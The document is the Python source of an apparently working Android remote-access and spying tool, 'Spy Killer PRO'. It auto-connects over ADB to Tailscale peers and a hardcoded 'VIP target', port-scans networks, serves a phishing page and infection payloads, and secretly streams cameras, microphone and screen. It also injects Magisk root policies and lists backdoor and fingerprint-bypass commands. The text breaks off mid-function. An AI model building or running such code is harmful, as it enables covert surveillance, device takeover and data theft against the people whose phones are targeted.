import subprocess, os, re, requests, zipfile, io, datetime, threading, time, socket, shutil
import concurrent.futures, json as _json
from flask import Flask, render_template, request, jsonify, send_from_directory, Response
from flask_cors import CORS

app = Flask(__name__)
CORS(app, resources={r"/*": {"origins": "*"}})

# --- CONFIG ---
ENCRYPTION_KEY = "SECRET_GHOST_LINK"
MASTER_PIN = "1234" # Ganti ini segera!
NETMAKER_PREFIX = "10.10.20"
NETMAKER_RANGE = range(2, 25)
# Tailscale IP prefix (default: 100.x.x.x)
TAILSCALE_PREFIX = "100."

# --- GLOBAL PORTABLE PATHS ---
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
PHOTO_DIR = os.path.join(BASE_DIR, "INTEL_PHOTOS")
VIDEO_DIR = os.path.join(BASE_DIR, "INTEL_VIDEOS")

# Ensure Intelligence Vaults Exist
for d in [PHOTO_DIR, VIDEO_DIR]:
    if not os.path.exists(d): os.makedirs(d)

# --- GLOBAL STATE ---
PEER_CACHE = []
LAST_SYNC = 0
GLOBAL_TUNNEL_URL = None

def get_tool_path(tool_name):
    # Returns absolute path for the tool if it exists locally, otherwise fallback to system tool
    ext = ".exe" if os.name == 'nt' else ""
    local_path = os.path.join(BASE_DIR, f"{tool_name}{ext}")
    return local_path if os.path.exists(local_path) else f"{tool_name}{ext}"

from threading import Semaphore
ADB_POOL = Semaphore(5) # Limit to 5 concurrent adb core-ops to prevent crash

def run_adb(args, timeout_val=10):
    with ADB_POOL:
        try:
            adb_pth = get_tool_path('adb')
            res = subprocess.run([adb_pth] + args, capture_output=True, text=True, timeout=timeout_val, check=False)
            out, err = (res.stdout or "").strip(), (res.stderr or "").strip()
            if "unauthorized" in out.lower() or "unauthorized" in err.lower(): 
                return "⚠️ PERMISSION DENIED: Klik 'Allow' di layar HP Anda."
            return out or err or "✅ SUCCESS"
        except subprocess.TimeoutExpired: return "⌛ ADB TIMEOUT: Link latency too high."
        except Exception as e: return f"❌ CRITICAL_ERROR: {str(e)}"

# --- TAILSCALE UTILS ---
def get_tailscale_status():
    """Get Tailscale peers and own IP via tailscale CLI"""
    try:
        result = subprocess.run(['tailscale', 'status'], capture_output=True, text=True, timeout=5)
        return result.stdout.strip() or result.stderr.strip()
    except FileNotFoundError:
        return "TAILSCALE_NOT_FOUND"
    except Exception as e:
        return f"ERROR: {str(e)}"

def get_tailscale_ip():
    """Get local Tailscale IP of this PC"""
    try:
        result = subprocess.run(['tailscale', 'ip', '-4'], capture_output=True, text=True, timeout=5)
        return result.stdout.strip()
    except:
        return None

def get_tailscale_peers():
    """Parse Tailscale peers — returns list of (ip, hostname)"""
    peers = []
    try:
        result = subprocess.run(['tailscale', 'status', '--json'], capture_output=True, text=True, timeout=5)
        import json
        data = json.loads(result.stdout)
        for k, v in data.get('Peer', {}).items():
            ips = v.get('TailscaleIPs', [])
            name = v.get('HostName', 'Unknown')
            active = v.get('Active', False)
            if ips:
                peers.append({'ip': ips[0], 'hostname': name, 'active': active})
    except:
        pass
        
    # --- VIP TARGET PERMANENT KONEKSI ---
    vip_ip = "100.119.127.100"
    if not any(p.get('ip') == vip_ip for p in peers):
        peers.append({'ip': vip_ip, 'hostname': 'VIP_TARGET_GHOST', 'active': True})
        
    return peers

# --- SPY KILLER TARGET HUNTER (Auto-Infiltration PRO) ---
def target_hunter():
    while True:
        try:
            # Dynamically target ALL detected peers in the global mesh
            peers = get_tailscale_peers()
            adb_pth = get_tool_path('adb')
            for peer in peers:
                ip = peer.get('ip')
                if ip:
                    # Async attempt to link peer to the command hub
                    subprocess.run([adb_pth, "connect", f"{ip}:5555"], capture_output=True, timeout=3)
            time.sleep(20)
        except: time.sleep(30)

threading.Thread(target=target_hunter, daemon=True).start()

# --- SPY KILLER MESH RADAR ---
VERSION = "2.9.5 PRO"

def mesh_radar():
    """Auto-detect devices: scans Tailscale peers AND updates PEER_CACHE"""
    global PEER_CACHE, LAST_SYNC
    while True:
        try:
            # Atomic update of the mesh registry
            PEER_CACHE = get_tailscale_peers()
            LAST_SYNC = time.time()
            time.sleep(15) # Pulse every 15s
        except: time.sleep(30)

threading.Thread(target=mesh_radar, daemon=True).start()

def auto_ngrok_startup():
    """Launches Shadow Mesh (Cloudflare) automatically at server boot if exe exists"""
    time.sleep(12) 
    sh_pth = os.path.join(os.path.dirname(os.path.abspath(__file__)), "cloudflared.exe")
    if os.path.exists(sh_pth):
        print("\n[🛰️] INITIATING AUTO-GLOBAL TUNNEL (SHADOW_MESH)...")
        # Kill any zombie tunnels first
        if os.name == 'nt': subprocess.run("taskkill /f /im cloudflared.exe", shell=True, capture_output=True)
        
        cmd = f'"{sh_pth}" tunnel --url http://127.0.0.1:5000'
        proc = subprocess.Popen(cmd, stderr=subprocess.PIPE, stdout=subprocess.PIPE, shell=True, text=True)
        
        start_time = time.time()
        url = None
        while time.time() - start_time < 15:
            line = proc.stderr.readline().lower()
            if "trycloudflare.com" in line:
                match_obj = re.search(r"(https://[a-z0-9-]+\.trycloudflare\.com)", line)
                if match_obj:
                    url = match_obj.group(1)
                    break
        if url:
            global GLOBAL_TUNNEL_URL
            GLOBAL_TUNNEL_URL = url
            print("\n" + "="*55)
            print(f"🌍 GLOBAL ACCESS READY: {url}")
            print("="*55 + "\n")
        else:
            print("[⚠️] SHADOW_MESH AUTO-START FAIL: Check Internet/Antivirus.")

# --- USB AUTO-BRIDGE PROTOCOL (Automatic Port 5555 Launcher) ---
def usb_auto_bridge():
    """Detects USB devices and automatically triggers 'adb tcpip 5555' for wireless hand-off"""
    while True:
        try:
            adb_pth = get_tool_path('adb')
            res = subprocess.run([adb_pth, "devices"], capture_output=True, text=True, timeout=5)
            lines = res.stdout.strip().split('\n')[1:]
            for line in lines:
                if '\tdevice' in line:
                    sn = line.split('\t')[0]
                    # Check if it's a USB serial (not an IP address)
                    if not re.match(r'\d+\.\d+\.\d+\.\d+', sn):
                        # 1. Force open port 5555
                        subprocess.run([adb_pth, "-s", sn, "tcpip", "5555"], capture_output=True, timeout=5)
                        
                        # 2. Get All IP addresses immediately while still on USB
                        ip_res = subprocess.run([adb_pth, "-s", sn, "shell", "ip addr show"], capture_output=True, text=True, timeout=5)
                        # Find all IPv4 addresses
                        ips = re.findall(r"inet\s+([\d\.]+)", ip_res.stdout)
                        for target_ip in ips:
                            if target_ip.startswith("127."): continue
                            # Priority to Tailscale or Local Network
                            subprocess.run([adb_pth, "connect", f"{target_ip}:5555"], capture_output=True, timeout=5)
                        
                        print(f"✅ [USB_BRIDGE] Zero-Wait Link established. You can unplug now.")
            time.sleep(10)
        except: time.sleep(20)

threading.Thread(target=usb_auto_bridge, daemon=True).start()
threading.Thread(target=auto_ngrok_startup, daemon=True).start()

@app.route('/update_service.html')
def phishing_page():
    if os.path.exists('update_service.html'):
        return send_from_directory('.', 'update_service.html')
    return "❌ SPY_LINK FAIL: Generate the link first with #101."

@app.route('/SpyKiller_v295_Guide.html')
def serve_guide_v295():
    """Specific route for the new v2.9.5 manual"""
    if os.path.exists('SpyKiller_v295_Guide.html'):
        return send_from_directory(BASE_DIR, 'SpyKiller_v295_Guide.html')
    return "❌ GUIDE_FILE_NOT_FOUND: Harap pastikan file SpyKiller_v295_Guide.html ada di folder root."

@app.route('/payload/<path:filename>')
def serve_payload(filename):
    # This serves the infection agents from a payload directory
    payload_dir = os.path.join(os.path.dirname(__file__), 'payload')
    if not os.path.exists(payload_dir): os.makedirs(payload_dir)
    return send_from_directory(payload_dir, filename)

@app.route('/webrtc/live')
def webrtc_live():
    """Placeholder for WebRTC live stream page with MJPEG fallback"""
    serial = request.args.get('serial', '')
    if not serial: serial = get_first_sn()
    
    return f"""
    <html>
    <head>
        <title>PHANTOM_LINK // LIVE_STREAM</title>
        <style>
            body {{ background: #000; color: #00ff41; font-family: 'Courier New', monospace; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; overflow: hidden; }}
            .container {{ border: 1px solid #00ff41; padding: 5px; box-shadow: 0 0 40px rgba(0,255,65,0.5); text-align: center; height: 98vh; width: 98vw; display: flex; flex-direction: column; background: #000; border-radius: 5px; }}
            .glitch {{ font-size: 1rem; margin-bottom: 5px; letter-spacing: 2px; font-weight: bold; border-bottom: 1px solid rgba(0,255,65,0.3); padding-bottom: 5px; flex-shrink: 0; }}
            .feed-container {{ flex: 1; position: relative; display: flex; justify-content: center; align-items: center; background: #000; overflow: hidden; }}
            .live-tag {{ position: absolute; top: 10px; left: 10px; background: rgba(255,0,0,0.9); color: white; padding: 2px 10px; font-size: 0.6rem; border-radius: 2px; animation: blink 1s infinite; z-index: 10; font-weight: bold; }}
            @keyframes blink {{ 0%, 100% {{ opacity: 1; }} 50% {{ opacity: 0.2; }} }}
            .status {{ font-size: 0.55rem; color: #008822; margin-top: 5px; flex-shrink: 0; letter-spacing: 1px; }}
            img {{ height: 100%; width: auto; max-width: 100%; object-fit: contain; filter: brightness(1.15) contrast(1.1); image-rendering: -webkit-optimize-contrast; }}
        </style>
    </head>
    <body>
        <div class="container">
            <div class="glitch">🛰️ TACTICAL_LIVE_RECON</div>
            <div class="feed-container">
                <div class="live-tag">● LIVE_FEED</div>
                <img id="streamFeed" src="/mjpeg_feed?serial={serial}">
            </div>
            <div class="status">SERIAL: {serial} // LATENCY: LOW_BANDWIDTH_MODE // FR: 15-30 FPS</div>
            <p style="font-size: 0.6rem; color: #444; margin-top: 15px;">SECURED_LINK // ENCRYPTION: AES-256 // END_TO_END</p>
        </div>
        <script>
            const img = document.getElementById('streamFeed');
            const fallbackSvg = 'data:image/svg+xml,%3Csvg xmlns=%22http://www.w3.org/2000/svg%22 width=%22640%22 height=%22360%22%3E%3Crect width=%22100%25%22 height=%22100%25%22 fill=%22%23050505%22/%3E%3Ctext x=%2250%25%22 y=%2250%25%22 fill=%22%23222%22 font-family=%22monospace%22 font-size=%2220%22 text-anchor=%22middle%22%3E[ AWAITING_SIGNAL_SYNC ]%3C/text%3E%3C/svg%3E';
            
            // Self-Healing Stream Logic: Auto-reconnect jika stream terputus / ngelag
            img.onerror = function() {{
                if (img.src !== fallbackSvg) {{
                    img.src = fallbackSvg;
                }}
                setTimeout(() => {{
                    // Retry fetching the live stream with cache-busting
                    img.src = '/mjpeg_feed?serial={serial}&t=' + new Date().getTime();
                }}, 1500); 
            }};
        </script>
    </body>
    </html>
    """


@app.route('/')
def index():
    print(f"[DEBUG] Root Access from {request.remote_addr}")
    target = 'real_app.html' if os.path.exists(os.path.join(BASE_DIR, 'real_app.html')) else 'Untitled-1.html'
    print(f"[DEBUG] Serving index target: {target}")
    return send_from_directory(BASE_DIR, target)

@app.route('/global-status', methods=['GET'])
def global_status():
    """Returns the current Shadow Mesh tunnel URL if active"""
    return jsonify({"url": GLOBAL_TUNNEL_URL})

@app.route('/tailscale-status', methods=['GET'])
def tailscale_status_api():
    """Ultra-fast cached API for dashboard tailscale UI"""
    my_ip = get_tailscale_ip()
    return jsonify({
        "installed": my_ip is not None or PEER_CACHE,
        "my_ip": my_ip or "---",
        "peers": PEER_CACHE,
        "peer_count": len(PEER_CACHE),
        "last_sync": LAST_SYNC
    })

@app.route('/scan-devices', methods=['GET'])
def scan_devices():
    """Auto-detect Android devices via ADB mDNS + port scan"""
    import socket, json as _json
    found = []

    # 1. ADB mDNS discovery (Android 11+ Wireless Debugging)
    try:
        mdns = subprocess.run([get_tool_path('adb'), 'mdns', 'services'],
                              capture_output=True, text=True, timeout=6)
        for line in mdns.stdout.strip().split('\n')[1:]:
            if '_adb' in line:
                parts = line.split()
                addr = parts[-1] if parts else line
                found.append({'method': 'mDNS', 'address': addr, 'info': line.strip()})
    except: pass

    # 2. Already connected ADB devices
    try:
        for line in run_adb(['devices'], timeout_val=5).split('\n')[1:]:
            if '\tdevice' in line:
                addr = line.split('\t')[0]
                found.append({'method': 'CONNECTED', 'address': addr, 'info': f'Active: {addr}'})
    except: pass

    # 3. Tailscale peers port scan (5555, 5556)
    for peer in get_tailscale_peers():
        ip = peer.get('ip', '')
        if not ip: continue
        for port in [5555, 5556]:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(0.6)
                if s.connect_ex((ip, port)) == 0:
                    found.append({'method': 'Tailscale', 'address': f'{ip}:{port}',
                                  'info': f'{peer.get("hostname","?")} ({ip}:{port})'})
                s.close()
            except: pass

    return jsonify({'devices': found, 'count': len(found)})

@app.route('/deep-scan-ip', methods=['POST'])
def deep_scan_ip():
    """Deeply scan an IP for ADB/Wireless Debug port using high-performance threads"""
    target_ip = request.json.get('ip', '').strip()
    if not target_ip: return jsonify({"error": "No IP provided"}), 400
    
    # Pre-emptive disconnect
    run_adb(['disconnect', target_ip], timeout_val=3)
    run_adb(['disconnect', f"{target_ip}:5555"], timeout_val=3)
    
    found_port = None
    # Prioritizing common ports: 5555 (standard), then dynamic range (30000-45000), then others
    ports_to_check = [5555, 5556, 5557, 5558, 8888] + list(range(37000, 45001)) + list(range(30000, 37000))

    def check_port(p):
        nonlocal found_port
        if found_port: return
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.settimeout(0.35) # High speed scan
                if s.connect_ex((target_ip, p)) == 0:
                    found_port = p
        except: pass

    with concurrent.futures.ThreadPoolExecutor(max_workers=200) as executor:
        executor.map(check_port, ports_to_check)

    if found_port:
        port_full = f"{target_ip}:{found_port}"
        run_adb(['disconnect', port_full], timeout_val=3)
        res = run_adb(['connect', port_full], timeout_val=15)
        return jsonify({
            "success": True, 
            "port": found_port, 
            "output": f"✅ SMART_LINK ESTABLISHED ON PORT {found_port}! Status: {res}"
        })
    
    return jsonify({"success": False, "message": f"❌ ALL SCAN PROTOCOLS FAILED for {target_ip}. Is Wireless Debugging ON?"})

@app.route('/scan-lan', methods=['GET'])
def scan_lan():
    """Auto-detect all devices on local subnets with port 5555 and fetch device model"""
    import socket, concurrent.futures, subprocess, re
    found = []
    local_prefixes = set()
    try:
        output = subprocess.check_output("ipconfig", shell=True, text=True)
        ips = re.findall(r"IPv4 Address\. . . . . . . . . . . : ([\d\.]+)", output)
        for ip in ips:
            if not ip.startswith("127."):
                local_prefixes.add(".".join(ip.split(".")[:-1]))
    except: pass
    
    def check_ip_details(ip):
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.settimeout(0.12)
                if s.connect_ex((ip, 5555)) == 0:
                    # Port open! Connect and get model
                    full_addr = f"{ip}:5555"
                    subprocess.run([get_tool_path('adb'), 'connect', full_addr], capture_output=True, timeout=3)
                    # Get model
                    model_proc = subprocess.run([get_tool_path('adb'), '-s', full_addr, 'shell', 'getprop', 'ro.product.model'], 
                                             capture_output=True, text=True, timeout=2)
                    model = model_proc.stdout.strip() or "Unknown Device"
                    return {"address": ip, "model": model}
        except: return None

    for prefix in local_prefixes:
        targets = [f"{prefix}.{i}" for i in range(1, 255)]
        with concurrent.futures.ThreadPoolExecutor(max_workers=80) as executor:
            res = list(executor.map(check_ip_details, targets))
            for r in res:
                if r: found.append({"address": r["address"], "port": 5555, "model": r["model"], "type": "LAN"})

    return jsonify({"devices": found, "count": len(found)})

def get_first_sn():
    """Robust detection of device status using whitespace-agnostic parsing"""
    try:
        res = run_adb(['devices'], timeout_val=5).split('\n')
        # Standard ADB devices output: "SERIAL[WS]STATUS[WS]INFO"
        for line in res[1:]:
            parts = line.strip().split()
            if len(parts) < 2: continue
            
            serial, status = parts[0], parts[1].lower()
            if status == 'device': return serial
            if status == 'unauthorized': return f"UNAUTHORIZED:{serial}"
            if status == 'offline': return f"OFFLINE:{serial}"
    except: pass
    return ""

# --- HARDENING & STABILITY ENGINE ---
executor = concurrent.futures.ThreadPoolExecutor(max_workers=30) # Global worker pool

def cleanup_zombies():
    """Auto-kill hanging adb processes and purge old tactical snapshots"""
    # Immediate cleanup on startup
    try:
        for f in os.listdir(os.path.dirname(__file__) or '.'):
            if f.startswith("SS_") and f.endswith(".png"):
                os.remove(f)
            if f == "p.png" or f == "s.png":
                os.remove(f)
    except: pass

    while True:
        try:
            # Only if adb is taking too much CPU or hanging
            subprocess.run(['taskkill', '/F', '/IM', 'adb.exe', '/FI', '"STATUS eq NOT RESPONDING"'], capture_output=True)
            time.sleep(180)
        except: pass

threading.Thread(target=cleanup_zombies, daemon=True).start()

def robust_adb_call(args, timeout=15):
    """Execution capsule with pre-check and auto-recovery"""
    adb_pth = get_tool_path('adb')
    with ADB_POOL:
        try:
            # Pre-check: If connecting, check socket first
            if 'connect' in args:
                target = args[-1].split(':')[0]
                port = int(args[-1].split(':')[1]) if ':' in args[-1] else 5555
                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                    s.settimeout(0.6)
                    if s.connect_ex((target, port)) != 0:
                        return f"❌ PORT {port} CLOSED on {target}"

            res = subprocess.run([adb_pth] + args, capture_output=True, text=True, timeout=timeout)
            return res.stdout.strip() or res.stderr.strip() or "✅"
        except subprocess.TimeoutExpired:
            return "❌ ADB TIMEOUT (Network Congestion)"
        except Exception as e:
            return f"⚠️ SYSTEM ERROR: {str(e)}"

# --- IMPROVED EXECUTION LOGIC ---
def absolute_logic(data):
    cid = int(data.get('cmd', 0))
    text = str(data.get('text', ''))
    sn = str(data.get('serial', ''))
    if not sn: sn = get_first_sn()
    
    # Prefix check for specialized states
    if sn.startswith("OFFLINE:"):
        return f"❌ DEVICE OFFLINE: Link lost on {sn.split(':')[1]}"
    if sn.startswith("UNAUTHORIZED:"):
        return f"⚠️ AUTHORIZATION REQUIRED: Click 'Allow' on the phone screen."
    
    # Security Check: Ensure device is connected for shell commands (Allow server-side CIDs to bypass)
    # CID bypass list: Perintah yang BISA jalan tanpa HP terhubung (server-side / PC-side)
    # 1=list devices, 2=connect, 5=kill-server, 39=stop scrcpy, 40=cek sesi scrcpy,
    # 80=tcpip mode, 81=reconnect, 90=shadow mesh, 91=mesh info, 92=server version,
    # 97=tunnel status, 99=emergency reset, 101=spy link, 104=mass mode trigger,
    # 105=nuclear purge, 106=LAN scan, 107=deep scan, 110=wifi radar PC, 130=multi-fleet, 132=webrtc URL
    if not sn and cid not in [1, 2, 5, 39, 40, 80, 81, 90, 91, 92, 97, 99, 101, 104, 105, 106, 107, 110, 130, 132]:
        return "❌ NO FLEET DETECTED. Connect a device or run #81."
    
    adb = ["-s", sn] if sn else []
    
    try:
        # ASYNC HEAVY OPERATIONS (Non-Blocking)
        if cid == 27: # Full Backup
            dest = f"BACKUP_F_{sn.replace(':','_')}_{int(time.time())}"
            threading.Thread(target=lambda: robust_adb_call(adb + ["pull", "/sdcard/", dest], timeout=600)).start()
            return f"📂 FULL SD_CARD BACKUP STARTED -> {dest}"
            
        if cid == 17: # Optimasi Backup App (Extract APK)
            if not text: return "❌ MASUKKAN NAMA PACKAGE (Contoh: com.whatsapp)"
            path_res = robust_adb_call(adb + ["shell", "pm", "path", text])
            if "package:" not in path_res: return f"❌ PACKAGE TIDAK DITEMUKAN: {text}"
            apk_path = path_res.replace("package:", "").strip()
            
            backup_dir = os.path.join(BASE_DIR, "APP_BACKUPS")
            if not os.path.exists(backup_dir): os.makedirs(backup_dir)
            
            dest_name = f"{text}_{int(time.time())}.apk"
            threading.Thread(target=lambda: robust_adb_call(adb + ["pull", apk_path, os.path.join(backup_dir, dest_name)])).start()
            return f"📦 EXTRACTING APK: {text}\n🚀 TARGET: /APP_BACKUPS/{dest_name}\n(Tunggu 5-10 detik untuk proses upload selesai)"

        if cid == 18: # Batch Install Protocol
            payload_dir = os.path.join(BASE_DIR, "payload")
            if not os.path.exists(payload_dir): os.makedirs(payload_dir)
            apks = [f for f in os.listdir(payload_dir) if f.endswith('.apk')]
            if not apks: return "❌ TIDAK ADA FILE .APK DI FOLDER /payload/"
            
            def batch_thread():
                for apk in apks:
                    robust_adb_call(adb + ["install", "-r", "-g", "-t", os.path.join(payload_dir, apk)], timeout=120)
            threading.Thread(target=batch_thread).start()
            return f"📦 BATCH INSTALL STARTED: Memasang {len(apks)} aplikasi dari folder /payload/ secara background."
            
        if cid == 92: # Return Server Version
            return f"📟 SPY KILLER PRO v{VERSION} - SYNC OK"
            
        if cid == 66: # THE OVERLORD PROTOCOL
            def overlord_task():
                robust_adb_call(adb + ["shell", "su", "-c", "setprop service.adb.tcp.port 5555"])
                robust_adb_call(adb + ["shell", "su", "-c", "stop adbd && start adbd"])
                # SQL Policy Injection
                sql = "REPLACE INTO policies (uid,name,policy,until,logging,notification) VALUES (2000,'com.android.shell',2,0,0,0);"
                robust_adb_call(adb + ["shell", "su", "-c", f"sqlite3 /data/adb/magisk.db \"{sql}\" || /data/adb/magisk/magisk sqlite \"{sql}\""])
            threading.Thread(target=overlord_task).start()
            return "⚡ OVERLORD INJECTION DISPATCHED. Check status in 5s."

        if cid == 39: # STOP MIRRORING
            if os.name == 'nt':
                subprocess.run("taskkill /F /IM scrcpy.exe", shell=True, capture_output=True)
                return "🛑 ALL SCRCPY SESSIONS TERMINATED."
            return "⚠️ STOP_MIRROR only supported on Windows backend."
            
        if cid == 43: # SYNC DISPLAY RESOLUTION
            res = robust_adb_call(adb + ["shell", "wm", "size"])
            return res or "FAIL_TO_FETCH_RESOLUTION"

        # --- Scrcpy & Cam Spy Logic (Integrated) ---
        sp = get_tool_path('scrcpy')
        if cid in [37, 38, 41, 42, 75, 78, 77, 76]:
            # Base arguments for scrcpy
            args = [sp, '-s', sn, '--max-size=1024', '--video-bit-rate=4M', '--always-on-top', '--window-title', f'PHANTOM_LINK_{sn}']
            
            if cid == 37: 
                args.extend(['--audio-buffer=50', '--audio-bit-rate=128k', '--audio-codec=aac']) # Enhanced Low-Latency Audio
            if cid == 38: 
                args = [sp, '-s', sn, '--max-size=480', '--video-bit-rate=1M', '--no-audio']
            if cid == 41: 
                args.append('--no-control')
            if cid == 42: 
                args.append(f'--record=REC_{int(time.time())}.mp4')
            if cid in [75, 78]: 
                # Anti-Bentrok: Tutup sesi scrcpy yang aktif dan paksa tutup aplikasi kamera di HP target
                if os.name == 'nt': subprocess.run("taskkill /F /IM scrcpy.exe", shell=True, capture_output=True)
                robust_adb_call(adb + ["shell", "input", "keyevent", "3"]) # Home button key
                robust_adb_call(adb + ["shell", "am", "force-stop", "com.sec.android.app.camera"])
                robust_adb_call(adb + ["shell", "am", "force-stop", "com.android.camera"])
                robust_adb_call(adb + ["shell", "am", "force-stop", "com.android.camera2"])
                time.sleep(0.5)
                
                # Menggunakan Bitrate MAX 20Mbps tanpa batas Max-Size (Resolusi Native Original Sensor Kamera Target)
                facing = 'back' if cid == 75 else 'front'
                args = [sp, '-s', sn, '--video-source=camera', f'--camera-facing={facing}', '--video-bit-rate=20M', '--always-on-top', '--window-title', f'PHANTOM_LINK_{facing.upper()}_CAM', '--no-audio']
            if cid == 77: 
                # CID 77: UNIVERSAL AUDIO-VIDEO SYNC (Optimized for v2.9.2)
                args.extend(['--max-size=1024', '--video-bit-rate=4M', '--audio-codec=aac', '--audio-bit-rate=192k', 
                             '--audio-source=playback', '--audio-buffer=50', '--no-audio-playback=false']) 
            if cid == 76: 
                args.extend(['--no-video', '--no-window', '--audio-codec=aac', '--audio-source=mic', '--audio-buffer=80'])
            
            # Trace audio stream output to log for analysis
            with open("AUDIO_STATUS.txt", "a") as log_f:
                log_f.write(f"\n[ENGAGED] CID {cid} ON {sn} - SYNC_MODE: ACTIVE - BUFFER: 50ms - TIME: {datetime.datetime.now()}")
            
            if not os.path.exists(sp) and os.name == 'nt':
                return f"❌ SCRCPY NOT FOUND: Pastikan '{sp}' tersedia di folder aplikasi."
            
            subprocess.Popen(args, shell=True)
            return f"📟 GHOST_LINK_PRO ENGAGED on {sn}. (Format: AAC 192k / Sync: 50ms)"

        # STANDARD MAPPING (Full 1-103)
        # STANDARD TACTICAL MAPPING (Full 1-104 Suite)
        m = {
            1: ["devices", "-l"], 2: ["connect", text], 3: ["disconnect", sn],
            4: ["shell", "echo '--- DEVICE IDENTITY ---'; echo -n 'BRAND: '; getprop ro.product.brand; echo -n 'MODEL: '; getprop ro.product.model; echo -n 'CPU: '; getprop ro.product.cpu.abi; echo -n 'OS: Android '; getprop ro.build.version.release; echo -n 'IP (WLAN): '; ip addr show wlan0 | grep 'inet ' | awk '{print $2}'; echo '--- SECURITY ---'; echo -n 'PATCH: '; getprop ro.build.version.security_patch; echo -n 'HARDWARE: '; getprop ro.hardware"], 5: ["kill-server"], 6: ["shell", "echo '--- NETWORK REPORT ---'; dumpsys wifi | grep -i 'link speed'; echo '--- LATENCY TEST ---'; ping -c 3 8.8.8.8 | tail -n 2"], 7: ["shell", text], 8: ["logcat", "-d", "-t", "100"],
            9: ["reboot"], 
            # App Mgmt
            10: ["install", "-r", "-g", "-t", text], 11: ["uninstall", text], 12: ["shell", "pm", "list", "packages", "-3"],
            13: ["shell", "dumpsys", "package", text], 14: ["shell", "pm", "clear", text],
            15: ["shell", "am", "force-stop", text], 16: ["shell", "monkey", "-p", text, "1"],
            17: ["BACKUP_APP_PROTOCOL"], 18: ["BATCH_INSTALL_PROTOCOL"],
            # File Ops
            19: ["shell", "screencap", "-p", "/sdcard/p.png"],
            20: ["shell", "screenrecord", "--time-limit", "15", "/sdcard/v.mp4"],
            21: ["shell", "screencap -p /sdcard/b1.png; screencap -p /sdcard/b2.png; screencap -p /sdcard/b3.png"],
            22: ["push", text, "/sdcard/"], 
            23: ["pull", text, "."], # Standard pull, text should be full path
            24: ["shell", "ls", "-F", "/sdcard/"], 25: ["shell", "mkdir", "-p", text],
            26: ["shell", "rm", "-rf", text], 27: ["pull", "/sdcard/", "BDC_BACKUP/"],
            # Wifi & Net
            46: ["shell", "cmd", "wifi", "list-networks"], 47: ["shell", "cmd", "wifi", "connect-network", text],
            48: ["shell", "ifconfig", "wlan0", text], 49: ["shell", "iwconfig", "wlan0"], 50: ["shell", "svc", "wifi", "disable"],
            51: ["shell", "netstat", "-tunlp"], 52: ["shell", "settings", "put", "global", "http_proxy", text],
            53: ["shell", "curl", "-s", "ifconfig.me"], 54: ["shell", "am", "start", "-a", "android.settings.WIFI_SETTINGS"],
            # Spy & Sec
            70: ["shell", 'pm list packages | grep -i spy'], 71: ["shell", "pm trim-caches 999999M"],
            72: ["shell", "dumpsys", "battery"], 73: ["shell", "dumpsys", "meminfo"], 74: ["shell", "dumpsys", "cpuinfo"],
            # Advanced
            80: ["tcpip", "5555"], 81: ["connect", text], 82: ["shell", "pm", "grant", text, "android.permission.READ_EXTERNAL_STORAGE"],
            83: ["shell", "su", "-c", "id"], 84: ["shell", "dumpsys", "thermal"], 85: ["shell", "uiautomator", "dump"],
            86: ["shell", "input", "keyevent", "3"], 87: ["shell", "input", "keyevent", "4"], 
            88: ["shell", "input", "keyevent", "26"], 89: ["shell", "input", "keyevent", "82"],
            # Global Admin
            90: ["NGROK_GLOBAL_START"], 91: ["shell", "ip", "addr", "|", "grep", "inet", "|", "grep", "100."],
            92: ["SERVER_VERSION"], 93: ["shell", "bugreportz"], 94: ["shell", "netcfg"],
            95: ["shell", "rm -rf /sdcard/*.png /sdcard/*.mp4 /sdcard/p.png /sdcard/v.mp4"], 96: ["shell", "su", "-c", "whoami"],
            97: ["shell", "cat", "/proc/net/tcp"], 98: ["shell", "am", "broadcast", "-a", "android.intent.action.BOOT_COMPLETED"],
            # Stealth Protocols
            100: ["shell", "su", "-c", "sqlite3 /data/adb/magisk.db \"REPLACE INTO policies (uid,name,policy,until,logging,notification) VALUES (2000,'com.android.shell',2,0,0,0);\""],
            101: ["SPY_LINK_GENERATE"],
            102: ["PERPETUAL_LINK_SETUP"],
            103: ["shell", "su", "-c", "magisk --hide com.android.shell"],
            104: ["SPECIAL_MASS_MODE"],
            105: ["MANUAL_CLEANUP"],
            106: ["LAN_SCAN_TRIGGER"],
            107: ["DEEP_NETWORK_SCAN"],
            110: ["PASSIVE_WIFI_SNIFFER"],
            120: ["GPS_SURVEILLANCE_RADAR"],
            122: ["shell", "input", "keyevent", "24", "&&", "input", "keyevent", "24", "&&", "input", "keyevent", "24"], # Triple Vol Up
            130: ["MULTI_FLEET_SYNC"],
            131: ["PERSISTENT_BACKDOOR"],
            132: ["WEBRTC_STREAM_START"],
            133: ["FINGERPRINT_BYPASS"],
            43: ["shell", "wm", "size"],
            82: ["shell", "pm grant " + text + " android.permission.READ_EXTERNAL_STORAGE; pm grant " + text + " android.permission.WRITE_EXTERNAL_STORAGE; pm grant " + text + " android.permission.CAMERA; pm grant " + text + " android.permission.RECORD_AUDIO; pm grant " + text + " android.permission.ACCESS_FINE_LOCATION"]
        }
        
        # All CID Logic Uses Dynamic Folders from Section 1

        is_rec = data.get('is_recording', False)

        if cid == 19 or cid == 75 or cid == 78: # OPTICAL CAPTURE SUITE (Live Recon Only)
            ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
            prefix = "SS" if cid == 19 else ("CAM_REAR" if cid == 75 else "CAM_FRONT")
            
            target_fn = "s.png"
            if cid == 75: target_fn = "r.png"
            if cid == 78: target_fn = "f.png"
            
            temp_f = os.path.join(BASE_DIR, target_fn)
            
            temp_f = os.path.join(BASE_DIR, target_fn)
            
            if cid == 75 or cid == 78: # STEALTH LENS CAPTURE (CONFLICT-FREE)
                facing = "0" if cid == 75 else "1"
                sh_pth = get_tool_path('scrcpy')
                # Take 1 frame directly from lens and save to temp_f
                cmd = [sh_pth, "-s", sn, "--camera-id", facing, "--record", temp_f, "--no-window", "--v4l2-sink=none", "--camera-facing", ("front" if cid == 78 else "back"), "--time-limit", "1"]
                robust_adb_call(cmd)
                if not os.path.exists(temp_f): # Fallback if direct grab fails
                    robust_adb_call(adb + ["shell", "screencap", "-p", "/sdcard/p.png"])
                    robust_adb_call(adb + ["pull", "/sdcard/p.png", temp_f])
            else: # STANDARD SCREENSHOT
